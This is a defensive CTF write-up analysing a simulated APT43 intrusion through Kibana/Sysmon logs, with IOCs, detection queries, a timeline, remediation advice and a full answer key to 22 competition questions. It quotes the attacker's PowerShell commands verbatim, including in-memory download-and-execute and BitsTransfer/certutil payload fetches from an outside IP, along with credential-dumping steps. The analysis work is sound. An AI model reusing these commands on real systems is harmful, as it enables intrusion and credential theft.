# APT43 (Kimsuky) Intrusion Analysis - Cybertrust MA Spring CTF 2026

**Competition:** Cybertrust Massachusetts Spring CTF 2026 (powered by Immersive Labs)  
**Team:** BSU Bears - Bridgewater State University  
**Result:** 1st Place  
**Format:** 4-hour Cyber Range Exercise (CRE) + Executive Briefing  
**Tools:** Elastic/Kibana (ELK), Sysmon, Velociraptor, Flare VM  
**Target environment:** Bartertown Group (`bartertowngroup.com` domain)

---

## Overview

This writeup covers the investigation of a simulated APT43 (Kimsuky) intrusion against a fictional organization called Bartertown Group. The scenario reproduced an initial access chain originating from a compromised third-party document site, leading to credential theft, lateral movement, and exfiltration of two top-secret files. All investigation was performed exclusively through Elastic/Kibana (ELK) using Sysmon logs and Windows event telemetry due to technical issues with other provided tools.

APT43, also tracked as Kimsuky, is a North Korean state-sponsored threat actor active since at least 2012. Known targets include defense contractors, diplomatic entities, and organizations holding sensitive intellectual property.

---

## Environment

Detection stack:

- Windows system and security logs forwarded to Elasticsearch/Kibana
- Sysmon with [sysmon-modular](https://github.com/olafhartong/sysmon-modular) configuration
- Velociraptor agents on all in-range hosts
- Flare VM (with associated reverse engineering tooling)

Key hosts:

| Host | IP | Role |
|---|---|---|
| `off-wrk03.bartertowngroup.com` | 10.10.70.198 | Initial compromise (user: `e.marvin`) |
| `dev-wrk01.bartertowngroup.com` | - | Secondary compromise (user: `a.boyer`) |
| `fs01.bartertowngroup.com` | - | Internal file server, exfiltration target |
| `dc01.bartertowngroup.com` | - | Domain controller |
| `prox01.bartertowngroup.com` | 10.10.30.103 | Internal host contacted by attacker PowerShell |

---

## Attack Chain

### 1. Initial Access - Compromised Third-Party Site

> **Q1: What was the name of the malicious Word document downloaded by a Bartertown Group employee?**  
> **A: `2023-05-12-COMPANY-PROPOSAL.docm`**

> **Q2: What system was initially compromised?**  
> **A: `off-wrk03.bartertowngroup.com`**

> **Q3: What user was the victim of the initial compromise?**  
> **A: `e.marvin`**

A third-party document sharing site used by Bartertown Group employees was compromised. A legitimate business proposal was replaced with a macro-enabled Word document. Employee `e.marvin` downloaded it via Firefox on `off-wrk03`.

**Sysmon Event ID 11 (FileCreate)** captured the download:

```
@timestamp:     Jun 19, 2023 @ 12:57:18.054
event.code:     11
event.action:   File created (rule: FileCreate)
file.name:      2023-05-12-COMPANY-PROPOSAL.docm
file.path:      C:\Users\e.marvin\Downloads\2023-05-12-COMPANY-PROPOSAL.docm
process.name:   firefox.exe
host.name:      off-wrk03.bartertowngroup.com
user.name:      e.marvin
host.ip:        10.10.70.198
```

**KQL used:**
```kql
file.name: "2023-05-12-COMPANY-PROPOSAL.docm" AND event.code: "11"
```

The same malicious document was later found planted on the `\IT\` internal share on `fs01`, timestamped Jun 19, 2023 @ 13:27:03 - confirming the attacker staged it there for the internal phishing campaign.

![Kibana log showing the malicious .docm present on the \IT\ share at 13:27](screenshots/01-docm-on-it-share-kibana.png)

MITRE: `T1199` (Trusted Relationship), `T1566.001` (Spearphishing Attachment)

---

### 2. Execution - Macro, DLL Side-Loading, PowerShell

> **Q4: After executing the malicious Word document, what "image" was loaded that was used maliciously as part of the initial compromise attack chain?**  
> **A: `taskschd.dll`**

> **Q5: The aforementioned DLL spawns a second process, which in turn spawns a PowerShell child process used to download the attacker's implant. What string was contained within the `process.command_line`?**  
> **A:**
> ```
> "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -Command "& {([System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData('http://52.16.248.109/updater.exe')).GetType('ProcessHollowing.Program'))::Main(''.Split())}"
> ```

Opening the `.docm` triggered a macro that loaded `taskschd.dll`. This DLL spawned a child process which in turn launched PowerShell. The PowerShell command used `System.Reflection.Assembly::Load` with `DownloadData` to pull and execute an implant from `http://52.16.248.109/updater.exe` entirely in memory - a process hollowing technique with no file dropped to disk at this stage.

**Sysmon Event ID 7 (ImageLoad)** captured the DLL load:

```
@timestamp:         Jun 19, 2023 @ 12:58:10.125
event.code:         7
file.name:          taskschd.dll
process.entity_id:  {e0c33a6d-50bd-6490-a401-000000006f02}
host.name:          off-wrk03.bartertowngroup.com
```

**KQL used:**
```kql
host.name: "off-wrk03.bartertowngroup.com" AND event.code: "7" AND process.entity_id: "{e0c33a6d-50bd-6490-a401-000000006f02}"
```

**Sysmon Event ID 22 (DNS Query)** showed PowerShell beaconing out:

```
@timestamp:             Jun 19, 2023 @ 12:58:49.521
event.code:             22
process.name:           powershell.exe
dns.question.name:      prox01.bartertowngroup.com
dns.resolved_ip:        10.10.30.103
user.name:              e.marvin
host.name:              off-wrk03.bartertowngroup.com
```

> **Q9: What file was downloaded and decoded as part of the initial compromise attack chain?**  
> **A:**
> ```
> powershell -windowstyle hidden -Command "& {Start-BitsTransfer -ProxyUsage NoProxy -Source http://52.16.248.109/formal.txt -Destination C:\Users\e.marvin\Downloads\formal.txt; certutil -decode c:\Users\e.marvin\Downloads\formal.txt c:\Users\e.marvin\Downloads\MSupdater.exe}"
> ```

A second-stage download used `Start-BitsTransfer` to pull `formal.txt` from the C2 server, then `certutil -decode` to convert it into `MSupdater.exe` - a common LOLBin abuse pattern for evading detection.

MITRE: `T1204.002` (Malicious File), `T1059.001` (PowerShell), `T1055.012` (Process Hollowing), `T1140` (Deobfuscate/Decode Files)

---

### 3. Discovery - Environment Enumeration

> **Q6: What is one of the two `whoami` command flags used by the attacker to enumerate privileges of the compromised user account?**  
> **A: `/all`**

> **Q10: What Bartertown Group internal document did the attacker view, which would have assisted them in enumerating the company file shares?**  
> **A: `BTG File Share Guide (CONFIDENTIAL)`**

> **Q13: What Windows command was executed by the attacker, giving them a list of users to target in the internal phishing campaign?**  
> **A: `net user /dom`**

> **Q14: How many users are there in the domain?**  
> **A: 51**

After gaining a foothold, the attacker spent approximately two hours mapping the environment from `off-wrk03`:

| Command | Purpose | MITRE |
|---|---|---|
| `whoami /all` | Enumerate user privileges and group memberships | T1033 |
| `net localgroup administrators` | Identify local admins | T1069.001 |
| `net user /dom` | List all 51 domain accounts | T1087.002 |
| `net group "Domain Admins" /dom` | Identify Domain Admin accounts | T1069.002 |
| Read `BTG File Share Guide (CONFIDENTIAL)` | Map internal file share infrastructure | T1083 |

Kibana log showing `net user /dom` executed at 13:29:53 on `off-wrk03`:

![Kibana log showing net user /dom executed at 13:29:53](screenshots/02-net-user-dom-kibana.png)

The range environment showed the full output of `net user /dom` - all 51 domain accounts returned from `dc01.bartertowngroup.com`, with `m.kozner` visible in the list:

![Range terminal showing full net user /dom output with all 51 domain accounts](screenshots/05-net-user-dom-range-output.png)

The `BTG File Share Guide (CONFIDENTIAL)` was located in the `\IT\` share on `fs01` alongside the planted malicious document. File Explorer on the compromised workstation showed it in Recent files:

![File Explorer on off-wrk03 showing BTG File Share Guide in recent files on the IT share](screenshots/06-file-explorer-it-share.png)

The guide was found in the IT Docs share with its full filename visible, confirming what the attacker read to learn the file share layout:

![IT share on fs01 showing BTG File Share Guide (CONFIDENTIAL) properties](screenshots/07-btg-file-share-guide-it-share.png)

**KQL used:**
```kql
host.name: "off-wrk03.bartertowngroup.com" AND event.code: "1" AND user.name: "e.marvin"
```

---

### 4. Credential Access - mailpv.exe and Mimikatz

> **Q11: What is the name of the first third-party tool used to assist the attacker in further enumerating user credentials?**  
> **A: `mailpv.exe`**

> **Q17: What was the name of the second third-party tool used that assisted the attacker in further enumerating user credentials?**  
> **A: `mimikatz.exe`**

> **Q19: Which Domain Admin's password hash was leaked during the attack?**  
> **A: `m.kozner`**

Two attacker tools were deployed for credential harvesting:

- **`mailpv.exe`** (NirSoft Mail PassView) - harvested stored email credentials from the compromised workstation
- **`mimikatz.exe`** - extracted the NTLM password hash of Domain Administrator `m.kozner` from LSASS memory

Kibana log showing `mailpv.exe` executed from `C:\Users\e.marvin\Downloads\` at 13:21:53:

![Kibana log showing mailpv.exe executed from e.marvin Downloads folder](screenshots/03-mailpv-execution-kibana.png)

> **Q7: What was the name of the custom malware executable dropped to disk?**  
> **A: `rundll32.exe`**

> **Q8: What is one of the original filenames for this piece of malware as seen in the wild?**  
> **A: `myfile.exe`**

The custom malware masqueraded as `rundll32.exe`. A VirusTotal lookup on its hash (`d3e2c0943952285ce359fcbf28472491`) confirmed the sample and surfaced its known filenames in the wild, including `myfile.exe`:

![VirusTotal results showing malware hash, known filenames including myfile.exe and rundll32.exe](screenshots/04-virustotal-malware-names.png)

The hash itself was surfaced from a Kibana log at 13:11:01:

![Kibana log showing the malware hash d3e2c0943952285ce359f2491](screenshots/09-malware-hash-kibana.png)

With `m.kozner`'s hash obtained, the attacker had effective domain-wide access.

MITRE: `T1003` (OS Credential Dumping), `T1003.001` (LSASS Memory)

---

### 5. Persistence - Registry Run Key and Winlogon

> **Q20: Which persistence method did the attackers use to secure their foothold within the network?**  
> **A: Winlogon**

Two persistence mechanisms were established:

**Registry Run Key:**
```
HKCU\Software\Microsoft\Windows\CurrentVersion\Run\MSupdater
-> C:\Users\e.marvin\AppData\Roaming\SubDir\MSUpdater.exe
```

**Winlogon modification** - registry key tampered to survive reboots:
```
HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon
```

MITRE: `T1547.001` (Registry Run Keys), `T1547.004` (Winlogon Helper DLL)

---

### 6. Lateral Movement - Internal Phishing and Shared Drive Poisoning

> **Q12: Which Bartertown Group file share was used by the attacker to host the malicious Word document for the internal phishing campaign?**  
> **A: `\IT\`**

> **Q15: What was the email subject line of the internal phishing email sent to `a.boyer`?**  
> **A: `RE: Review of customer document`**

> **Q16: What folder did `a.boyer` save the malicious Word document into?**  
> **A: `/Documents/`**

> **Q18: Shortly after, the attacker uploaded a malicious binary via RDP storage drive attachment. What is the name of this executable?**  
> **A: `Updater.exe`**

Two simultaneous lateral movement techniques were used:

**Taint Shared Content:** `2023-05-12-COMPANY-PROPOSAL.docm` was planted on `\\fs01\IT\`, accessible to any domain user.

**Internal Spearphishing:** A spoofed email from `e.marvin@bartertowngroup.com` with subject `RE: Review of customer document` was sent to `a.boyer` (CC: `m.kozner`, `c.eichmann`). The message body:

> *"Could you please review the document titled '2023-05-12-COMPANY-PROPOSAL' that I have shared onto the IT Docs folder. I need this document to be verified ASAP as it is a high profile client of ours and is waiting for our proposal."*

The internal phishing email as it appeared in Thunderbird on the range:

![Internal phishing email in Thunderbird showing sender e.marvin, subject RE: Review of customer document, and recipients including m.kozner](screenshots/10-internal-phishing-email.png)

`a.boyer` opened the document on `dev-wrk01`, saving it to `/Documents/`. Kibana Field Statistics for `user.name: "a.boyer"` showed `mimikatz.exe` and `updater.exe` in the top `process.command_line` values, confirming the tools ran on the second host:

![Kibana field statistics for a.boyer showing mimikatz.exe and updater.exe in top process command lines](screenshots/11-kibana-aboyer-field-stats-mimikatz-updater.png)

![Kibana process command line field statistics for a.boyer showing full list including WINWORD opening the malicious docm](screenshots/13-kibana-aboyer-commandlines-fullview.png)

MITRE: `T1534` (Internal Spearphishing), `T1080` (Taint Shared Content), `T1021.001` (RDP)

---

### 7. Collection and Exfiltration

> **Q21: What Windows command was used to enumerate the file share storing company top-secret documents?**  
> **A:**
> ```powershell
> powershell invoke-command -computername fs01.bartertowngroup.com -scriptblock {dir 'C:\Shares\Internal Restricted\'}
> ```

> **Q22: List one of the top-secret file names that were exfiltrated.**  
> (See filenames below)

> **Q - How many top-secret documents were exfiltrated?**  
> **A: 2**

Using `m.kozner`'s stolen credentials, the attacker issued a remote PowerShell command from `dev-wrk01` to enumerate the restricted share on `fs01`. Kibana captured this command at 14:14:11:

![Kibana showing the remote PowerShell invoke-command targeting fs01 Internal Restricted share at 14:14](screenshots/12-kibana-powershell-share-enumeration.png)

Two top-secret documents were accessed and transmitted to `52.16.248.109`. The Internal Restricted share on `fs01` as seen from the compromised workstation:

![Internal Restricted share on fs01 showing the two exfiltrated top-secret documents](screenshots/14-internal-restricted-share-exfil-files.png)

```
C:\Shares\Internal Restricted\2023-01-02-WEAPONS-RESEARCH-TOP-SECRET.txt
C:\Shares\Internal Restricted\2023-03-06-PORTFOLIO-MANAGEMENT-TOP-SECRET.docx
```

MITRE: `T1039` (Data from Network Shared Drive), `T1041` (Exfiltration Over C2 Channel)

---

## MITRE ATT&CK Summary

| Phase | What Happened | Technique ID |
|---|---|---|
| Initial Access | Malicious `.docm` from compromised third-party site | T1199, T1566.001 |
| Execution | Macro -> `taskschd.dll` -> PowerShell -> process hollowing; `certutil` decode | T1204.002, T1059.001, T1055.012, T1140 |
| Persistence | Registry Run Key + Winlogon modification | T1547.001, T1547.004 |
| Discovery | `whoami`, `net user /dom`, `net group`, file share guide, share enumeration | T1033, T1087.002, T1069.001, T1069.002, T1083, T1135 |
| Credential Access | `mailpv.exe` + `mimikatz.exe` -> DA hash | T1003, T1003.001 |
| Lateral Movement | Internal phishing, tainted `\IT\` share, RDP drive upload | T1534, T1080, T1021.001 |
| Collection + Exfiltration | Remote PowerShell share enum; 2 docs exfiltrated over C2 | T1039, T1041 |

---

## Full Question Log

| # | Question | Answer |
|---|---|---|
| 1 | Name of malicious Word document downloaded | `2023-05-12-COMPANY-PROPOSAL.docm` |
| 2 | System initially compromised | `off-wrk03.bartertowngroup.com` |
| 3 | User victim of initial compromise | `e.marvin` |
| 4 | DLL loaded maliciously after macro execution | `taskschd.dll` |
| 5 | PowerShell `process.command_line` string | `...Assembly::Load...DownloadData('http://52.16.248.109/updater.exe')...ProcessHollowing...` |
| 6 | `whoami` flag used to enumerate privileges | `/all` |
| 7 | Name of custom malware executable dropped to disk | `rundll32.exe` |
| 8 | Original filename of the malware as seen in the wild | `myfile.exe` |
| 9 | File downloaded and decoded as part of attack chain | `formal.txt` -> decoded to `MSupdater.exe` via `certutil` |
| 10 | Internal document viewed to enumerate file shares | `BTG File Share Guide (CONFIDENTIAL)` |
| 11 | First third-party credential tool | `mailpv.exe` |
| 12 | File share used to host malicious document for internal phishing | `\IT\` |
| 13 | Windows command used to list domain users | `net user /dom` |
| 14 | Number of users in the domain | 51 |
| 15 | Internal phishing email subject line | `RE: Review of customer document` |
| 16 | Folder `a.boyer` saved the malicious document into | `/Documents/` |
| 17 | Second third-party credential tool | `mimikatz.exe` |
| 18 | Binary uploaded via RDP storage drive | `Updater.exe` |
| 19 | Domain Admin whose hash was stolen | `m.kozner` |
| 20 | Persistence method used | Winlogon |
| 21 | Command used to enumerate the restricted file share | `powershell invoke-command -computername fs01.bartertowngroup.com -scriptblock {dir 'C:\Shares\Internal Restricted\'}` |
| 22 | Exfiltrated top-secret file names | `2023-01-02-WEAPONS-RESEARCH-TOP-SECRET.txt`, `2023-03-06-PORTFOLIO-MANAGEMENT-TOP-SECRET.docx` |

---

## Key IOCs

| Type | Value |
|---|---|
| Malicious document | `2023-05-12-COMPANY-PROPOSAL.docm` |
| Malicious DLL | `taskschd.dll` |
| Custom malware (disk) | `rundll32.exe` (masquerading); original filename `myfile.exe` |
| Malware hash | `d3e2c0943952285ce359fcbf28472491` |
| Encoded payload | `formal.txt` |
| Decoded malware | `MSupdater.exe` / `MSUpdater.exe` at `C:\Users\e.marvin\AppData\Roaming\SubDir\` |
| RDP-uploaded binary | `Updater.exe` |
| Credential tools | `mailpv.exe`, `mimikatz.exe` |
| C2 server | `52.16.248.109` |
| Initial compromised host | `off-wrk03.bartertowngroup.com` (10.10.70.198) |
| Secondary host | `dev-wrk01.bartertowngroup.com` |
| Compromised user | `e.marvin` |
| Targeted DA | `m.kozner` |
| Internal phishing subject | `RE: Review of customer document` |
| Registry persistence key | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\MSupdater` |

---

## Detection Opportunities

| Sysmon Event ID | Description | What it caught in this investigation |
|---|---|---|
| 1 | Process Create | Discovery commands (`whoami`, `net user /dom`, `net group`); PowerShell child processes |
| 7 | Image Loaded | `taskschd.dll` load from within the Word process |
| 11 | File Create | `.docm` download from Firefox |
| 22 | DNS Query | PowerShell resolving internal/external hosts post-execution |

---

## KQL Reference

```kql
# Locate the malicious document download
file.name: "2023-05-12-COMPANY-PROPOSAL.docm" AND event.code: "11"

# Find the DLL load that preceded PowerShell execution
host.name: "off-wrk03.bartertowngroup.com" AND event.code: "7" AND process.entity_id: "{e0c33a6d-50bd-6490-a401-000000006f02}"

# PowerShell DNS queries (C2 beacon indicator)
process.name: "powershell.exe" AND event.code: "22"

# Scope all activity to the initial victim
host.name: "off-wrk03.bartertowngroup.com" AND user.name: "e.marvin"

# Hunt Updater.exe on secondary host
process.name: "Updater.exe"

# Find discovery commands run by attacker
host.name: "off-wrk03.bartertowngroup.com" AND event.code: "1" AND user.name: "e.marvin"

# Pivot to secondary victim
user.name: "a.boyer"
```

---

## Timeline

| Timestamp (UTC) | Event |
|---|---|
| Jun 19, 2023 12:57:18 | `2023-05-12-COMPANY-PROPOSAL.docm` downloaded via Firefox on `off-wrk03` |
| Jun 19, 2023 12:58:10 | `taskschd.dll` loaded by Word process |
| Jun 19, 2023 12:58:49 | PowerShell resolves `prox01.bartertowngroup.com`; process hollowing implant loaded |
| Jun 19, 2023 ~13:00 | `formal.txt` downloaded and decoded to `MSupdater.exe` via `certutil` |
| Jun 19, 2023 13:03 | `whoami /all`, `net localgroup administrators` run |
| Jun 19, 2023 13:11:01 | Malware hash visible in Kibana logs |
| Jun 19, 2023 13:18 | `BTG File Share Guide (CONFIDENTIAL)` read from network |
| Jun 19, 2023 13:21:53 | `mailpv.exe` executed from `C:\Users\e.marvin\Downloads\` |
| Jun 19, 2023 13:27:03 | Malicious `.docm` planted on `\\fs01\IT\` |
| Jun 19, 2023 13:29:53 | `net user /dom` - 51 accounts enumerated |
| Jun 19, 2023 13:30 | `net group "Domain Admins" /dom` |
| Jun 19, 2023 13:39 | Phishing email (`RE: Review of customer document`) sent to `a.boyer` |
| Jun 19, 2023 14:14:11 | Remote PowerShell enumerates `C:\Shares\Internal Restricted\` on `fs01` |
| Post-14:14 | `mimikatz.exe` deployed on `dev-wrk01`; `m.kozner` DA hash stolen |
| Post-14:14 | `Updater.exe` transferred to `dev-wrk01` via RDP |
| Post-14:14 | 2 top-secret documents exfiltrated to `52.16.248.109` |

---

## Remediation

**Immediate (48 hours)**
- Isolate `off-wrk03` and `dev-wrk01`
- Reset credentials for `e.marvin`, `a.boyer`, `m.kozner`, `c.eichmann`, and all Domain Admin accounts
- Rotate `krbtgt` password twice to invalidate potential Golden Tickets
- Block `52.16.248.109` at firewall, proxy, and DNS

**Short-term (2 weeks)**
- Disable macros organization-wide via Group Policy (or restrict to digitally signed only)
- Audit all third-party document-sharing sites used by employees
- Force password resets for all 51 domain accounts
- Scan all endpoints for IOCs listed above

**Long-term (90 days)**
- Deploy EDR across all endpoints
- Enforce MFA for all privileged accounts; implement dedicated admin workstations (PAWs)
- Implement application whitelisting - would have blocked `mailpv.exe`, `mimikatz.exe`, and `MSupdater.exe` outright
- Enable PowerShell script block logging (Event ID 4104)
- Implement security awareness training

**CIS Controls mapped to this incident:**

| CIS Control | Gap it addresses |
|---|---|
| Control 2 (Software Asset Management) | Unauthorized tools (`mailpv.exe`, `mimikatz.exe`) ran without detection |
| Control 9 (Email and Web Browser Protections) | Macros enabled; no internal email filtering caught the phishing |
| Control 6 (Access Control Management) | DA credentials accessible from a standard workstation; no MFA |

---

## Challenges

Due to technical issues with non-ELK resources provided during the exercise, all 22 questions were answered exclusively through Elastic/Kibana log analysis. Several questions required iterating on KQL filters or reconsidering field mappings before landing on the correct evidence. Operating within a single tool forced a deeper engagement with Sysmon telemetry than originally planned - particularly for questions involving DLL loads (Event ID 7) and process lineage, where the correct `process.entity_id` had to be traced manually across related events.

---

## References

- [MITRE ATT&CK - APT43](https://attack.mitre.org/groups/G1019/)
- [Mandiant APT43 Report](https://www.mandiant.com/resources/apt43-north-korea-cybercrime)
- [Sysmon Event ID Reference](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)
- [sysmon-modular configuration](https://github.com/olafhartong/sysmon-modular)
- [CIS Controls v8](https://www.cisecurity.org/controls/v8)
- [NirSoft Mail PassView](https://www.nirsoft.net/utils/mailpv.html)
